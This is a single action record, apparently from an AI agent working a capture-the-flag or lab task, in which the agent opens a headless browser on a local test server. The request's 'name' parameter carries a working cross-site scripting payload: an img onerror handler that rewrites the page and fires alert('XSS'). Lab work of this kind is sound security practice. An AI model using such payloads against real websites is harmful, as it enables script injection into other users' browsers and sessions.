# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"xss-verify","timeout":30,"url":"http://127.0.0.1:33079/page?name=%3Cimg/src=x/onerror=document.body.innerHTML=document.body.innerHTML+1%20onerror=alert('XSS')%0A//%0A"},"identifier":"browser_probe_flag_via_dom"}
```

